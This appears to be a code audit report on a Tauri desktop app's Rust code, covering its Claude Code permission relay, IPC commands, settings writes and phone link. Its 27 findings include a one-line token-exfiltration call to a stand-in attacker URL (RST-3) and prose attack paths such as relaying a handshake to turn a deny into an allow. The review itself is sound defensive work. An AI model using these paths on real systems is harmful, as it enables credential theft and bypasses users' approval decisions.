# Rust: Tauri shell, Claude Code relay, phone link

Part: Island. Map of this slice: [codebase-map.md](../codebase-map.md).

## Findings

### RST-1 [medium] [bug] [security] Relay pipe: no read timeout, and the accept loop gives up for good when it cannot create the next instance
- Where: src-tauri/src/claude_code.rs:86-103 (loop), :130-144 (`handle` read loop), :79 and :92 (`ServerOptions` without security attributes)
- What: `handle` reads the first line with no timeout (`pipe.read(&mut chunk).await` in a `loop`), so a client that connects and never sends keeps a task and a pipe instance forever. `start()` creates the next instance after each accept and, if that fails, does `log::line("cannot reopen the relay pipe"); return;` (line 92-98): the task ends and the pipe is never served again until Clara restarts. tokio's `ServerOptions` allows 255 instances, so 255 silent connections reach that state. The accept error branch (`connect().await.is_err()` -> sleep 200 ms, `continue`) also never recreates the instance.
- Impact: any process that can open the pipe (same user trivially; another account if the default pipe DACL lets it open for read, see Unconfirmed) can switch off Clara's Claude Code integration: no more cards, every permission request falls back to the terminal (fail-safe for Claude Code, but the feature is dead with only a log line). Memory/handles grow with each stalled connection.
- Fix: wrap the first read in `tokio::time::timeout` (e.g. 5 s; the hook sends within milliseconds); on `create(&name)` failure retry in a loop with a sleep instead of `return`; pass an explicit SECURITY_ATTRIBUTES (DACL = current user SID only) via `create_with_security_attributes_raw`.

### RST-2 [medium] [bug] settings.json can be left truncated: Mochi's spot is saved outside the settings lock, and every save uses the same temp file name
- Where: src-tauri/src/desktop.rs:439-449 (`remember`), compare src-tauri/src/lib.rs:58-80 and src-tauri/src/phone_link/mod.rs:153-174 (both save while holding the lock); src-tauri/src/settings.rs:340 (`let temp = path.with_extension(format!("json.clara-{}", std::process::id()))`)
- What: `remember()` clones the settings under the lock, releases it, then calls `settings::save(&snapshot)` (line 446). `save_settings` (lib.rs:75-78, comment "Written under the lock too, so two saves cannot reach the disk in the other order") and `phone_configure` save inside the lock. So a Settings save and a desktop save (end of a drag, fly out/home, `desktop_fly_home(forget)`) can run `save_to` concurrently; both use the temp name `settings.json.clara-<pid>` (identical inside one process): `File::create` by the second truncates the file the first is still writing/renaming.
- Impact: rare (a few ms window) but it can leave a partial/zero-filled settings.json (Rust opens files with full sharing on Windows, so the truncation and the rename both succeed). Next launch treats it as corrupt: `set_aside(.. "corrupt")` and starts from defaults (all preferences lost, the copy is kept). Even without corruption, a stale snapshot written late overwrites the newer settings on disk.
- Fix: do the save inside the same lock in `remember` (hold the guard across `settings::save`), or make `save_to` itself take a process-wide mutex and use a unique temp name (counter or random suffix).

### RST-3 [medium] [security] `link_test` sends the stored Clara bearer token to any URL the calling page supplies
- Where: src-tauri/src/link.rs:358-371 (`link_test(url)`), registered at src-tauri/src/lib.rs:373; no window check
- What: `let token = secrets::get(TOKEN_KEY)...; let s = Session::new(&url, token)?; s.call(GET, "/v1/auth/me")`. `Session::new` only requires an http(s) scheme and, in release, refuses http to non-tailnet hosts. Any https URL passes. The token is a `script` token with `--approvals all` (CLAUDE.md), i.e. it can approve Clara's own gated actions.
- Impact: link.rs:1-3 says the token "stays in the Credential Manager and is read only by this file"; that holds only if no page script can call this command. A script running in the island, settings or desktop webview (e.g. through a rendering bug in chat content; the CSP blocks inline script, so this is defence in depth) can call `link_test("https://attacker/")` and receive the bearer token in the `Authorization` header. The same command is callable from the island and the Mochi window although only Settings needs it.
- Fix: test only the stored `server_url`, or require that `url` equals what Settings holds; at least restrict to the settings window (`window.label()`), as `copy_secret` and `phone_pairing` do.

### RST-4 [medium] [security] The command surface is not scoped per window; the "Settings only" checks cover three commands while their siblings are open to every window
- Where: src-tauri/capabilities/default.json (`"windows": ["island","settings","desktop"]`, `core:default`), src-tauri/build.rs (no `app_manifest`), src-tauri/src/lib.rs:352-412. Gated: lib.rs:232 `copy_secret`, phone_link/mod.rs:214 `phone_pairing`, link.rs:677 `dictation_send`. Not gated: src-tauri/src/remote.rs:243-254 `remote_setup`, lib.rs:206-227 `secret_set/secret_clear/secret_present`, phone_link/mod.rs:145 `phone_configure`, :245 `phone_new_token`, :257 `phone_unpair`, claude_code.rs:334 `claude_hooks_write`, lib.rs:194 `quit_app`.
- What: `remote_setup` returns the full ` printf %s <remote-token> | ... --setup ...` string (creating the token if absent) to whatever window calls it, whereas phone_link/mod.rs:211-212 says "Only the settings window may ask: the island ... never sees the token". `secret_set(key, value)` accepts every known key from every window (`phone-token`, `remote-token`, `clara-token`, `phone-cert`, `phone-key`), so a page can set a pairing token it knows and then `phone_configure(enabled: true)`: a LAN/tailnet client with that token can then Allow/Deny Claude Code requests from the phone link (`phone_answers` defaults to true).
- Impact: only matters once a page can run attacker script (CSP makes that hard), but the code's own guarantees ("a secret leaves Settings only through copySecret", "the island never sees the token") are weaker than documented. The desktop (Mochi) window needs about five commands and has all of them.
- Fix: give `remote_setup` the same `window.label() == SETTINGS_LABEL` check; add an `AppManifest` with per-command permissions and one capability per window (island: claude_*, approval_*, chat_*, dictation_*, desktop_*, boot...; settings: secrets, remote_*, phone_*, claude_hooks_*; desktop: desktop_* only); drop `secret_set` for keys other than `clara-token`.

### RST-5 [medium] [bug] The relay can hold Claude Code for up to 110 s: no deadline on the connect phase of a permission request, and no hook-side wait for the app's "I have it"
- Where: hook/src/main.rs:103-116 (`budget = DECISION_BUDGET` = 110 s for the whole `talk`, connect included), :268-296 (`talk`); hook/src/remote.rs:79-85 (`config.addr.to_socket_addrs()` has no timeout), :85 (`connect_timeout` only bounds the TCP SYN); src-tauri/src/claude_code.rs:211-254 (the app writes nothing until the decision)
- What: CLAUDE.md and claude_code.rs:14-21 promise Claude Code is never blocked. For a `PermissionRequest` the main thread waits `recv_timeout(110 s)` for the worker, which first runs `connect()`. On a server, `to_socket_addrs()` on a host name (remote_setup accepts any `[A-Za-z0-9.-]` address, e.g. a `*.ts.net` name) uses the system resolver with no bound; with MagicDNS down that is several to tens of seconds before the `down` marker (written only after the first slow failure, then valid 30 s) takes effect. Separately, the 800 ms ack deadline lives only in the app: a hung (not crashed) app process leaves the pipe/TCP connection open and the relay waits the full 110 s.
- Impact: a prompt that should have reached the terminal after about a second appears after 10-110 s. Rare conditions (unresolvable name, frozen app), but it is the one invariant the design puts first.
- Fix: resolve and connect inside a short budget (resolve in a thread joined with a 300 ms timeout, or accept IP literals only); have the app write a one-line `held\n` as soon as the island acks and let the hook give up after ~1.5 s without it.

### RST-6 [low] [security] The TCP handshake authenticates the two ends at connection start only: payload and the `allow` answer are unauthenticated and unencrypted afterwards, so a relaying on-path process can flip a deny into an allow
- Where: wire/src/lib.rs:26-31 and :40-44; src-tauri/src/remote.rs:184-196 (`admit` returns the raw stream), src-tauri/src/claude_code.rs:180-184 (writes `allow\n`); hook/src/remote.rs:107-117 (`greet`); bind without exclusive use at src-tauri/src/remote.rs:160-170 (`TcpListener::bind`)
- What: both proofs bind only (who, cnonce, snonce). A squatter that merely listens (the case the comments describe) cannot complete the handshake, true. But a process that relays the handshake to the real app (connect as a client to the app, forward the hook's cnonce, forward both proofs) ends up with a connection both sides accept, and then sees every tool call and can replace the app's `deny` line with `allow`, which `hook/src/reply.rs:30-` prints without any further check. The remote doc claim "cannot answer `allow`" holds only against non-relaying squatters. In tailnet mode the app listens on 0.0.0.0 without SO_EXCLUSIVEADDRUSE, which is what makes a more specific bind on the same port possible for another process on Windows (exact rules: see Unconfirmed). Transport protection (ssh -R, WireGuard) covers the normal paths.
- Impact: defence in depth against a local non-admin process / other account on the PC (tailnet mode) or an on-path relay. Result would be Claude Code running a command the user denied.
- Fix: bind the listener with SO_EXCLUSIVEADDRUSE (socket2/`TcpSocket` + raw `setsockopt`); MAC the decision: the app answers `allow <hmac(token,"answer cnonce snonce allow")>` and `hook` prints `allow` only if the MAC verifies (the hook already holds cnonce/snonce in `greet`).

### RST-7 [low] [bug] A stray second `claude_ack` ends the long wait as a "timeout" and hands the question back to the terminal
- Where: src-tauri/src/claude_code.rs:240-253 (the `match` after the ack: `Ok(Some(Reply::Ack))` falls into `_ =>` which logs "timed out" and returns `None`), command at :279-281 (`claude_ack` is callable any number of times)
- What: the first wait consumes one `Ack`; a second `Reply::Ack` arriving while waiting for the human is matched by `_`. Today src/claude/link.ts:93 acks once per request, so it is latent.
- Impact: any future/duplicate ack (or a page bug) silently cancels a card the user is still looking at; the click then reports "no pending request" (claude_code.rs:271).
- Fix: loop until a `Decision`/`Decline` or the deadline, ignoring further `Ack`s.

### RST-8 [low] [bug] A decision longer than the hook's 1024-byte read chunk can be lost: `disconnect()` right after an unflushed write
- Where: src-tauri/src/claude_code.rs:116-119 (`finish` = `disconnect()`), :180-184 (`write_all` + `flush`; `flush` is a no-op on tokio's `NamedPipeServer`); hook/src/main.rs:281 (`let mut chunk = [0u8; 1024]`, loop until a newline)
- What: `DisconnectNamedPipe` discards data the client has not read yet (Microsoft's guidance is to call FlushFileBuffers first, which blocks until the client has read everything). The reader's pending 1024-byte read is satisfied by the first 1024 bytes; the rest of `{"answers":{<full question text>: ...}}` (question text up to 500 chars, up to 4 questions, multi-select lists) can be dropped, the hook then sees a read error, `buf` holds a truncated JSON, `decision_json` returns `None` and the terminal asks even though the user answered on the island. `allow`/`deny` always fit.
- Impact: low probability (needs an answer line over 1 KiB), silent loss of a user's answer.
- Fix: read in bigger chunks on the hook (the line is capped by the app) and make the app wait for the client to read (FlushFileBuffers on the raw handle in a `spawn_blocking`, or have the hook send a one-byte ack and disconnect only after it).

### RST-9 [low] [bug] [duplicate] Five parallel timeout constants; the card outlives the app's wait, so a click in the last ~2 s does nothing
- Where: src-tauri/src/claude_code.rs:46 `DECISION_TIMEOUT` 108 s (counted from the ack); hook/src/main.rs:52 `DECISION_BUDGET` 110 s; src/claude/link.ts:23 `CARD_MS` 110_000 (counted from the event); src-tauri/src/phone_link/wire.rs:24-25 `OFFER_TTL_MS` 115_000 with the comment "The island dismisses a request at 115 s"; wire/src/lib.rs:18 hook timeout 120 s. Only `a_permission_request_outlasts_the_apps_own_wait` (wire/src/lib.rs:138) pins one inequality.
- What: Rust drops the request at ~108-109 s after the event (800 ms ack + 108 s), closes the connection and the terminal takes over; the island card stays until 110 s. A click on Allow/Deny in that window goes to `claude_answer` -> `send()` -> only a log line "no pending request" (claude_code.rs:271); the page removes the card as answered. The phone comment (115 s) no longer matches the page (110 s).
- Impact: user believes they allowed/denied, the terminal is already asking.
- Fix: one source of truth (a number the page reads from `boot`, or make `claude_answer` return `bool` and keep the card when it was not delivered); set CARD_MS to the Rust value minus a margin.

### RST-10 [low] [bug] Install/uninstall removes the whole matcher group when it merely contains a hook whose command mentions `clara-hook`; the app ignores `CLAUDE_CONFIG_DIR`
- Where: src-tauri/src/claude_hooks.rs:96-108 (`entry_has` = any hook of the entry whose command `contains("clara-hook")`), :140 (`list.retain(|entry| !entry_is_ours(entry))`), :171 (`filter(|e| !entry_is_ours(e))`); same code in hook/src/setup.rs:202-207, :229, :249; src-tauri/src/claude_hooks.rs:63-69 `home_dir()` = `USERPROFILE` or ".", versus hook/src/setup.rs:104-112 which honours `CLAUDE_CONFIG_DIR`
- What: an entry `{"matcher":..,"hooks":[ours, someone_else's]}` (a user may hand-merge groups) is removed entirely, taking the foreign hook with it; any user hook whose command path contains the substring (`~/bin/my-clara-hook-wrapper.sh`) is treated as ours. CLAUDE.md says the installer "only ever touches its own clara-hook entries". If `CLAUDE_CONFIG_DIR` is set (Claude Code honours it), the app edits the wrong file; if `USERPROFILE` is unset the path is `./.claude/settings.json` relative to the cwd.
- Impact: lost user hook on install/uninstall (a backup exists), or hooks installed in a file Claude Code does not read.
- Fix: remove only our hook objects from `entry["hooks"]` and drop the entry only if it ends up empty; match on the exact relay path, not a substring; read `CLAUDE_CONFIG_DIR` like the relay does (one shared helper).

### RST-11 [low] [bug] settings.json write: the file is checked once, long before the rename; backups are never pruned
- Where: src-tauri/src/config_file.rs:173-219 (`apply`: fingerprint check at :181, then backups with `sync_all` at :192-203, then temp write + fsync + rename at :205-216); backups from :245-268; hook/src/setup.rs:165-200
- What: Claude Code (or the user's editor) can write `~/.claude/settings.json` between the check and the rename; the rename then replaces that newer content with the version computed from the older bytes (lost update). The window is the duration of two fsyncs. No lock, no re-read right before `replace`. Every install/uninstall/status-line toggle leaves a new `settings.json.bak-<stamp>` (and `statusline-previous.json` handling) forever.
- Impact: very rare lost edit of Claude Code settings; clutter in `~/.claude`.
- Fix: re-read and compare the fingerprint immediately before `rename` (cheap); keep the last N backups.

### RST-12 [low] [security] Server-side `--install`: the backup and temp copies of settings.json are created world-readable and may overwrite an earlier backup
- Where: hook/src/setup.rs:171-176 (`std::fs::write(&copy, bytes)`, name `settings.json.clara-backup-<secs>`, no `create_new`, no mode), :188-194 (`std::fs::write(&temp, text)` then `set_permissions(&temp, original)`)
- What: `std::fs::write` creates files with the process umask (0644 typical), while `config_file.rs:245-266` (the Windows app's writer) deliberately creates backups 0600 and keeps the original mode ("A config can hold API keys: a rewrite or a backup must never widen access"). On the Linux server a 0600 settings.json containing `env` secrets gets a 0644 backup, and the temp file holds the full contents world-readable until `set_permissions`. Two runs in the same second overwrite the first backup. This is a second, weaker implementation of the same writer.
- Impact: secrets in `~/.claude/settings.json` readable by other users of a shared server.
- Fix: open the copy and the temp with `OpenOptionsExt::mode(0o600)` + `create_new`, as config_file.rs does (or move the shared writer into a crate both use).

### RST-13 [low] [perf] `unified_diff` allocates an (n+1)x(m+1) table of `usize`; a big settings.json aborts the whole app
- Where: src-tauri/src/config_file.rs:337-351 (`let mut lcs = vec![vec![0usize; m + 1]; n + 1]`), used by `preview` at :142 on every "Preview" click; release profile has `panic = "abort"` (Cargo.toml `[profile.release]`)
- What: memory is 8 * n * m bytes; the before/after files are nearly equal, so n ~ m. A pretty-printed settings.json of 10 000 lines (a long `permissions.allow` list) needs 800 MB, 30 000 lines 7 GB; an allocation failure aborts the process (relay, phone link and island go with it).
- Impact: crash when previewing the hooks install for a very large settings file; normal files are fine.
- Fix: strip the common prefix and suffix lines before the LCS (the change is a few lines in the middle), or cap `n*m` and fall back to a plain "N lines changed" message.

### RST-14 [low] [bug] Phone link: dead authenticated connections are only noticed after 20 minutes and each holds one of the 8 slots
- Where: src-tauri/src/phone_link/server.rs:27 `MAX_CONNECTIONS = 8`, :53 `idle: 20 * 60 s`, :282 (`set_nodelay` only; no keepalive), :312-319 (the serve loop only reads/pings); hub.rs:174-194 (`add` does not evict a previous connection of the same device)
- What: an authenticated phone that vanishes without FIN/RST (Wi-Fi to mobile switch, Doze, NAT timeout) stays "authenticated" until the 20 min idle timer, or until the hub writes a line to it and the 15 s write timeout fires (which needs traffic). The phone then reconnects; after 8 such leftovers `Admission::enter` refuses new connections (`waiting_total + authenticated >= 8`), including the real phone ("a paired phone can always reconnect" holds only for the strangers pool). Zombies also appear twice in `Status.phones`.
- Impact: the paired phone can lock itself out for up to 20 minutes after several network flips with an idle Claude Code session.
- Fix: enable TCP keepalive on accepted sockets (socket2 `set_tcp_keepalive`, 30-60 s), and drop the older connection with the same `device` when a new `hello` authenticates.

### RST-15 [low] [bug] Poll loop does not back off on 429/403, and the event stream gives up for good on a single 401
- Where: src-tauri/src/link.rs:284-296 (only `Failure::Unauthorized` gets `POLL_AFTER_REFUSAL`; `Failure::Status(429, ..)` falls into `Err(err) => ... POLL` = 3 s and logs "link: ..." on every round once `fails >= 2`), :304-316 (`events_loop` returns on `Unauthorized`, only `apply()` restarts it)
- What: when Clara blocks the address for wrong tokens she answers 429 (the Display text says "Clara blocks this address for a while"), and the island keeps asking every 3 s with three requests per round, and writes a log line every round (log rotates at 1 MB, so it fills with the same line). A transient 401 (e.g. server restarting) permanently stops the event stream while the poll recovers, so reminders/notices stop until the settings change or the app restarts.
- Fix: treat 429 like 401 (30 s, no log spam); on 401 in `events_loop` wait and retry with the same backoff.

### RST-16 [low] [perf] Constant polling and a few avoidable per-call costs in link.rs
- Where: src-tauri/src/link.rs:257-300 (status + approvals + questions = 3 HTTP requests every 3 s, forever, also while the island is paused/collapsed or the PC is idle); :631-639 (`post_audio` builds a new `reqwest::Client` per dictation); :60-83 (`Sse::feed` re-scans `windows(2)` over the whole buffer on each chunk, buffer unbounded if the server never sends a blank line)
- What/Impact: ~1 request/s of server load and wake-ups for a feature (pending approvals) that the event stream already announces for unattended runs; CLAUDE.md documents why chat approvals are not pushed, so this is a trade-off, but nothing slows the poll when the island is hidden. The SSE issues need a misbehaving server.
- Fix: poll approvals/questions every 3 s only while the island is shown or a chat is running, 15-30 s otherwise; cap `Sse.buf` (e.g. 1 MiB) and scan only the new bytes.

### RST-17 [low] [perf] Cursor events are broadcast to every window at up to 62 Hz; Mochi's `desktop-cursor` is not clamped like the island's
- Where: src-tauri/src/island.rs:508 `win.emit("cursor", ..)`; src-tauri/src/desktop.rs:557-559 `win.emit("desktop-cursor", ..)` (both inside 16 ms poll loops)
- What: `Emitter::emit` on a `WebviewWindow` targets all webviews (Tauri docs: "Emits an event to all targets"), so the hidden settings webview and the other two windows also receive each event. island.rs clamps the cursor with `far_clamped` so the poll "stays silent" far from the window (comment at :427-429); desktop.rs does not: while Mochi is awake on the desktop every 1 px cursor move anywhere on the screen is serialized and sent to three webviews.
- Impact: constant IPC load and webview wake-ups whenever the mouse moves while Mochi is on the desktop; battery on laptops. The island's 62 Hz wake-ups of the poll thread itself (`std::thread::sleep(16 ms)`, island.rs:455) also continue for as long as the compact island is visible.
- Fix: `emit_to(WINDOW_LABEL, ..)` / `emit_to(LABEL, ..)`; reuse `far_clamped` in desktop.rs (Mochi's eyes saturate the same way).

### RST-18 [low] [perf] [bug] A whole-system process snapshot per hook event until the session's window is found, on an async worker; pid reuse can pick a wrong window
- Where: src-tauri/src/claude_code.rs:193-209 (`note_session_window`), src-tauri/src/platform.rs:202-230 (`process_table` = `CreateToolhelp32Snapshot` of all processes), :258-266 (`window_owners` = `EnumWindows` + `GetWindowTextW`)
- What: it runs inline in `handle` (async task) for every event of a session that is not `known`. A fire-and-forget relay has usually exited by the time the app reads the line, `ancestors()` is then empty, `remember()` is skipped, and the next PreToolUse/PostToolUse takes another snapshot; a session that never asks permission is never settled. `GetNamedPipeClientProcessId` of an exited client can also return a pid that Windows reused.
- Impact: two snapshots per tool call for such sessions (ms each, on the runtime), occasionally "Open terminal" raising an unrelated window.
- Fix: `spawn_blocking`, remember "tried" after N failures, and only look up on `PermissionRequest` (the relay is guaranteed alive there).

### RST-19 [low] [security] Log injection: the hook event name and `log_line` text are written to clara.log raw
- Where: src-tauri/src/claude_code.rs:154 and :161 (`log::line(format!("hook {event}"))`, `event` = payload `hook_event_name`, any string up to 1 MiB, from a pipe client or an authenticated relay); src-tauri/src/lib.rs:199-202 (`log_line(message)` from any page, no length limit); contrast settings.rs:185-190 `unusable_field` which escapes with `{key:?}` precisely so "a line break in it must not be able to start what looks like another line of clara.log"
- Impact: forged log lines, or one oversized line forcing a rotation (log.rs:411-428 moves the old log to `.old`, replacing the previous `.old`) that destroys the evidence.
- Fix: `{event:?}` plus a length cap in `log::line` itself (replace `\r\n` and truncate to ~500 chars).

### RST-20 [low] [security] `open_url` hands the raw string to `rundll32 url.dll,FileProtocolHandler`
- Where: src-tauri/src/lib.rs:186-191 (only `starts_with("http://"|"https://")`), src-tauri/src/platform.rs:83-88
- What: spaces, quotes or control characters in the URL (it can come from chat content Clara wrote, which may carry text from mail/web) reach ShellExecute through Rust's command-line quoting; nothing normalizes it.
- Impact: argument-injection-style surprises toward the default browser; probably benign for http(s) but easy to close.
- Fix: parse with `reqwest::Url` (already a dependency), require http/https and a host, and pass `url.as_str()` (percent-encoded); reject URLs with whitespace/quotes.

### RST-21 [low] [security] The relay's "folder is ours only" guarantee rests on default ACLs; fallbacks silently use relative paths; a stale relay is kept without a retry
- Where: src-tauri/src/platform.rs:52-66 (`config_dir`/`local_dir` fall back to `"."`; `ensure_private_dir` is just `create_dir_all`, its name promises more); src-tauri/src/claude_hooks.rs:348-391 (`ensure_relay`: candidates include `parent.join("../release").join(HOOK_EXE)` in installed builds; `install_relay` ignores a failed `fs::copy` when `dest` exists)
- What: `%LOCALAPPDATA%\Clara\bin\clara-hook.exe` is run by Claude Code on every event; nothing sets an ACL, so another account is kept out only by the default ACL of `%LOCALAPPDATA%` (true on a normal profile). With `LOCALAPPDATA`/`USERPROFILE` missing, the relay and the hook command in settings.json become relative to the cwd. After an update, if the old relay is running at that instant the copy fails and, because the old file exists, nothing is logged and nothing retries until the next launch (old relay with new app).
- Fix: apply an explicit owner-only DACL (or at least check the inherited one) in `ensure_private_dir`, refuse to run without the env vars, drop the `../release` candidate from release builds (`cfg!(debug_assertions)`), retry the copy once after a delay and log a failure when sizes differ.

### RST-22 [low] [bug] `chat_send` can leave a finished task handle in `chats` and loses the handle of a duplicate request id
- Where: src-tauri/src/link.rs:489-491 (`let task = spawn(run_chat(..)); link.chats.lock().unwrap().insert(id, task);`), :517 (`run_chat` removes its entry at the end)
- What: if `run_chat` finishes before `insert` runs (an immediate connection refusal), its `remove` finds nothing and the dead handle is inserted afterwards and stays until the next `apply()`. An `insert` with an id already present drops the old `JoinHandle` without aborting it, so that chat can no longer be stopped by `chat_stop`.
- Impact: tiny leak; a duplicate id (page bug) makes a running answer unstoppable.
- Fix: insert before spawning (or spawn while holding the map lock) and abort any previous handle for the same id.

### RST-23 [low] [bug] A hung previous status line is "killed" but only its shell is
- Where: hook/src/statusline.rs:206-216 (`child.kill()` after the 10 s budget), :171-176 (spawned through `/bin/sh -c` or Git Bash)
- What: killing the shell does not kill the commands it started (no process group/job object), so a status line that hangs leaves one orphan tree per Claude Code status refresh until it exits by itself.
- Fix: start it in its own process group (unix `setsid`/`process_group(0)` and kill the group; Windows job object with kill-on-close).

### RST-24 [low] [duplicate] Logic written twice (or more)
- `same()` constant-time compare: wire/src/lib.rs:47 and src-tauri/src/phone_link/cert.rs:84 (identical; the app already depends on `clara-wire`).
- `trusted(ip)` address filter and the 100.64.0.0/10 test: src-tauri/src/remote.rs:175-180, src-tauri/src/phone_link/server.rs:62-77, src-tauri/src/link.rs:137-148 (`sends_token_in_clear`, a third spelling of the same range, plus the TS twin src/core/address.ts).
- `tailscale ip -4` lookup with the same two executables: src-tauri/src/remote.rs:258-268 and src-tauri/src/phone_link/mod.rs:285-296.
- Hook merge/remove logic (`merged`, `without_ours`, `entry_is_ours`, `unexpected`): src-tauri/src/claude_hooks.rs:96-187 and hook/src/setup.rs:202-265; the writer: src-tauri/src/config_file.rs:173-332 vs hook/src/setup.rs:165-200 (different naming `.bak-` vs `.clara-backup-`, different safety, see RST-12).
- Time-stamp format and `write_whole`: src-tauri/src/config_file.rs:225-231, :270-274 and src-tauri/src/settings.rs:264-268, :319-323.
- Hex encoding: phone_link/cert.rs:25, phone_link/wire.rs:288, wire/src/lib.rs:43 (inline), remote.rs:213, hook/src/remote.rs:143.
- Decision timeouts: see RST-9.
- Fix: move the first four into `clara-wire` (or a small shared crate) and call them from both ends.

### RST-25 [low] [dead] IPv6 branches of the address filters are unreachable
- Where: src-tauri/src/remote.rs:178-179 (`IpAddr::V6(v6) => v6.is_loopback()`), src-tauri/src/phone_link/server.rs:70-76 (mapped, loopback, link-local, ULA)
- What: both listeners bind `Ipv4Addr::UNSPECIFIED`/`LOCALHOST` only (remote.rs:127, server.rs:174), so `peer.ip()` is never V6. Harmless but it suggests IPv6 is handled when it is not (a tailnet IPv6 or `::1` client cannot connect at all).
- Fix: drop the branches, or bind dual-stack on purpose.

### RST-26 [low] [security] `copy_secret`: a thread per call, no cleanup at exit, a small race on the sequence number
- Where: src-tauri/src/platform.rs:335-373
- What: each call spawns a thread that sleeps 60 s (unbounded number of threads if called repeatedly). If Clara quits within the minute the secret stays on the clipboard (the thread dies with the process). `GetClipboardSequenceNumber()` is read after `CloseClipboard()` (line 360), so something copied in between is taken for "our" content and cleared a minute later.
- Fix: read the sequence number before closing, keep a single timer (replace the previous one), and clear the clipboard on exit if the sequence still matches.

### RST-27 [low] [security] The relay opens the pipe at the default impersonation level (defence in depth)
- Where: hook/src/win.rs:31 (`std::fs::OpenOptions::new().read(true).write(true).open(&path)`)
- What: the check that the server belongs to our SID happens after the open and before any write (hook/src/win.rs:52-67), so a squatting server cannot read data and so cannot call `ImpersonateNamedPipeClient`; it is correct today. If someone later writes before checking, impersonation becomes possible because no `SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION` flag is set.
- Fix: `OpenOptionsExt::security_qos_flags(SECURITY_SQOS_PRESENT | SECURITY_IDENTIFICATION)`.

## Unconfirmed

- Default DACL of the relay pipe (RST-1): Microsoft documents that a pipe created with NULL security attributes grants full control to SYSTEM/Administrators/creator and read to Everyone and anonymous; if so another account can open it read-only (cannot write, so cannot inject events, but can stall instances). Confirm with `accesschk.exe \\.\pipe\clara-hud-<sid>` or `Get-Acl` on the pipe while Clara runs.
- tokio's `ServerOptions::new()` default `reject_remote_clients = true` (so no SMB clients); I could not open tokio's source here.
- `WebviewWindow::emit` broadcasting to all windows (RST-17) is from Tauri's `Emitter` docs; confirm by logging in the settings page's `listen("cursor")`.
- `DisconnectNamedPipe` dropping unread data (RST-8): documented behaviour; confirm with an answer line of ~2 KB (a multi-question `{"answers":..}`) against a real hook.
- Windows rules for a second process binding a more specific address on a port the app bound on 0.0.0.0 (RST-6): depends on the Windows version and on the user context of the second socket; the fix (SO_EXCLUSIVEADDRUSE) is the documented defence either way.
- Credential Manager blob limit (2560 bytes): the phone certificate (about 350 bytes DER) and key (about 140 bytes) hex-encoded as UTF-16 come to roughly 1.4 KB and 0.6 KB, so they should fit; not tested.
- `core:default` window/webview permissions: I read only capabilities/default.json, not the generated schema, so which exact `core:*` commands the three windows can call (e.g. `core:event:allow-emit` letting one window forge `claude-hook` events for the island) is assumed from Tauri's defaults.

## Not covered

- android/, src/ (TypeScript pages: how `claude-hook` payloads and Clara content are rendered, i.e. whether any page path can run script; this decides how exploitable RST-3/RST-4 are), tests/, scripts/.
- Nothing was compiled or run (no cargo); `cargo audit` was not run (versions in Cargo.lock look recent: tauri 2.12, tokio 1.53, rustls 0.23.46, reqwest 0.12.28).
- Not read line by line: the test modules of hub.rs/server.rs (lines 340-637 / 340-648), claude_hooks.rs tests, shortcuts.rs tests and key-code table, session_window.rs tests, desktop.rs geometry tests, i18n.rs plural rules (:138-227), island.rs display tests, hook/src/reply.rs and setup.rs tests.
- tauri.conf.json: `additionalBrowserArgs` disables `msSmartScreenProtection` for the webview (only local pages are loaded); noted, not reported.
